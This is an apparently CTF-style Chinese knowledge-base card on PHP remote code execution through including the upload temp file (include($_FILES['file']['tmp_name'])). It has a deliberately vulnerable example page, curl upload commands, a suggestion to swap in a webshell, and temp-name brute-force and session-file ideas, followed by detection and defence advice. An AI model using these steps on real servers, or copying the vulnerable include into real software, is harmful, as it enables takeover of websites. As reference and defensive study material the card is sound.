---
id: web-php-file-inclusion-upload-tmp-name-direct-include-rce
title: PHP 上传临时文件包含：include($_FILES['file']['tmp_name']) 直接包含即 RCE；仅 LFI 时猜 /tmp/phpXXXXXX 或 PHPsession 文件
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-tmp-name-direct-include
tags:
- web
- php
- file-inclusion
- file-upload
- tmp-name
- rce
- getshell
- lfi
- session-file
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1496
  verified_at: '2026-12-22T00:56:26+08:00'
  notes: 已对照原文核对：multipart 上传临时文件生命周期（无保存逻辑也会在 /tmp 生成 phpXXXXXX、请求结束删除）、include($_FILES["file"]["tmp_name"]) 直接包含基型、仅 LFI 时猜临时目录/枚举 php 文件名/PHPsession 思路及 PHP Example，均与原文 0xF0/0xF1 段一致；已按原文补充 php\s{8} 与 PHP 实际 6 位的说明。dedup 仅命中自身草稿，与既有段错误驻留、phpinfo race、session.upload_progress 等变体卡不是同一链。原文未给完整利用实证，卡片已注明；无受影响版本/CVE。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-upload-tmp-name-direct-include-rce/
draft: false
kb_aliases:
- 上传临时文件包含
- tmp_name include
- $_FILES tmp_name 包含
- 临时文件包含 getshell
- /tmp/phpXXXXXX 爆破包含
- PHPsession 文件包含
- PHP 上传即包含
---

## 一句话结论

PHP 处理 multipart 上传时，即使页面没有任何保存逻辑，文件也会先写成临时文件（Linux 默认 `/tmp/phpXXXXXX`，6 位随机）并在请求期间存在；若页面有 `include($_FILES['file']['tmp_name'])` 这类把上传临时路径交给 include/require 的写法，POST 一个内容为 PHP 代码的文件即可在临时文件上直接执行（不经业务目录、不经过扩展名校验）；若只有 LFI 而拿不到 tmp_name，则要猜临时目录并枚举 `php` + 6 位随机文件名，或改去包含已知存在的 PHPsession 会话文件。

## 原理

- **上传临时文件生命周期**：PHP 解析 multipart/form-data 时先把上传内容写入 upload_tmp_dir（默认 /tmp）下的 `phpXXXXXX` 临时文件，`$_FILES[...]['tmp_name']` 指向它；请求结束时若脚本没有 move_uploaded_file 就自动删除。因此同一请求内 `include($tmp_name)` 能直接包含到攻击者上传的内容。
- **直接包含即任意代码执行**：`$f=$_FILES['file']['tmp_name']; include($f);` 一旦成立，上传文件里写 `<?php ... ?>` 就会被当 PHP 执行。因为不走业务保存流程（常有扩展名白名单/重命名），`test.jpg` 之类文件名同样生效，文件名/扩展名校验被完全绕过。
- **没有任何上传处理逻辑也会生成临时文件**：原文实测一个只 `@echo $_FILES['file']['tmp_name']` 的页面（不保存文件），POST 上传后 /tmp 下仍能看到 `phpXXXXXX` 临时文件；把页面内容清空后再用 curl 构造 multipart 上传、管道 `ls -al /tmp` 同样能观察到临时文件。
- **只有 LFI 且无 tmp_name 回显时**：需要猜 upload_tmp_dir（/tmp、/usr/php5/temp 等），多线程枚举 `php` + 6 位随机字符文件名（原文正则写作 `php\s{8}`，按 PHP 默认临时文件名 `phpXXXXXX` 实为 6 位）；或利用 PHP session 文件（PHPsessid 已知/可猜，先让 session 内容里带 PHP 代码再包含）；Windows 临时目录路径与命名不同，可尝试碰撞 tmp 名。
- **为什么通常要抢在请求结束前**：临时文件在请求结束即删，所以通过 LFI 读它必须在同一请求内或请求结束时前完成（需竞态）；而“直接 include tmp_name”天然在同一请求内完成，不需要竞争。

## 触发条件

- PHP 站点存在把用户可控路径交给 include/require 的代码，特别是 `include($_FILES[...]['tmp_name'])` 这类上传即包含写法，或存在 LFI 且能定位上传临时文件。
- `file_uploads=On`、upload_tmp_dir 可写（默认开启）。
- 可向站点 POST multipart 文件（无需登录，或按页面要求）。
- 仅 LFI 变体：能枚举/预测临时文件名或 PHPsession 文件名，且在请求期间包含。

## 利用步骤

1. 找到或构造指向上传内容的 include，如示例页 `<?php $f=$_FILES['file']['tmp_name']; if($f!=NULL){ include($f); } ?>`。
2. 准备文件：内容为 `<?php phpinfo();?>`（或 PHP webshell 代码），文件名任意。
3. 向页面 POST multipart（字段名 file）：`curl -F "file=@p.php" http://target/test.php`。
4. include 到临时文件 → payload 执行；phpinfo 验证后换成 webshell。
5. 仅 LFI 变体：先看能否回显 tmp_name；无回显则对 /tmp/php?????? 枚举（先上传，再并发猜名）；或把 PHP 代码写进已知 PHPsessid 的 session 文件后包含。

## PoC

示例页面（原文 PHP Example）：

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$f=$_FILES['file']['tmp_name'];
if($f!=NULL){
    echo "TMPFILE: $f\n";
    include($f);
};
?>
<form method='post' action='test.php' enctype='multipart/form-data'>
    <input name='file' type='file'/>
    <input type='submit'>
</form>
```

上传验证：

```bash
printf '<?php phpinfo();?>' > p.php
curl -F "file=@p.php" 'http://target/test.php'
```

观察临时文件（原文测试思路）：

```php
<?php @echo $_FILES['file']['tmp_name'];?>
```

```bash
# 把 test.php 清空后再 curl 上传，另一会话看临时目录
: > test.php
curl -F "file=@p.php" http://target/test.php
ls -al /tmp    # 应出现 phpXXXXXX（请求结束后被删）
```

说明：原文为思路示例与示例代码（作者提示“构造如上 example.php，传入一个写有 phpinfo() 的文件试试”），原文未给出完整利用实证；临时目录与随机字符数以目标 PHP 配置为准。

## 变体与关联

- 关联：[[ctf-web-phpinfo-lfi-tmp-upload-buffer-window-race]]（phpinfo 泄露 tmp_name + LFI 同请求包含）、[[web-php-file-inclusion-strip-tags-segfault-tmp-upload-dirlist]] 与 [[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（用 filter 让临时文件驻留后爆破 phpXXXXXX 再 LFI 包含）、[[web-php-file-inclusion-upload-then-unlink-race-include-webshell]]（上传即删竞态包含）、[[web-php-file-inclusion-upload-unlink-trailing-dot-persist-bruteforce-include]]、[[web-php-file-inclusion-base64-path-param-traversal-upload-temp-include-rce]]——这些卡是不同落点/竞态变体，本卡是最直接的 `include($_FILES['file']['tmp_name'])` 基型与“仅有 LFI”时的猜法。
- 变体：把包含点换成 `$_POST['hehe']` 等用户可控参数指向临时文件；Windows 下临时目录/命名不同，可尝试碰撞 `$_FILES['file']['tmp_name']`；可通配 PHPsession 文件（session 内容里放 PHP 代码）。
- 原文延伸设想：把该包含点与 webshell 免杀、PNG 隐写等组合（原文未给实证）。
- 边界：临时文件请求结束即删（要在同请求或竞态内包含）；`open_basedir` 限制包含范围；upload_tmp_dir 不可读；include 被禁用或上传内容未带 `<?php` 开标签时不执行。

## 检测与防御

- 检测（代码审计）：搜索同函数/同文件中出现 `include`/`require` 与 `$_FILES[...]['tmp_name']` 的写法（上传即执行特征）；关注对 upload_tmp_dir 的读/包含。
- 检测（运行时）：请求内对 `/tmp/php*` 的 include/open 事件；上传后立即有临时文件被包含；短时间大量对 `/tmp/php??????` 的访问（枚举猜名）。
- 防御：不把任何用户可控输入（含 tmp_name）传入 include/require；上传一律先 move_uploaded_file 再校验扩展名与内容；配置 open_basedir 缩小包含范围；不需要上传的站点关闭 file_uploads；临时目录与网站代码隔离。
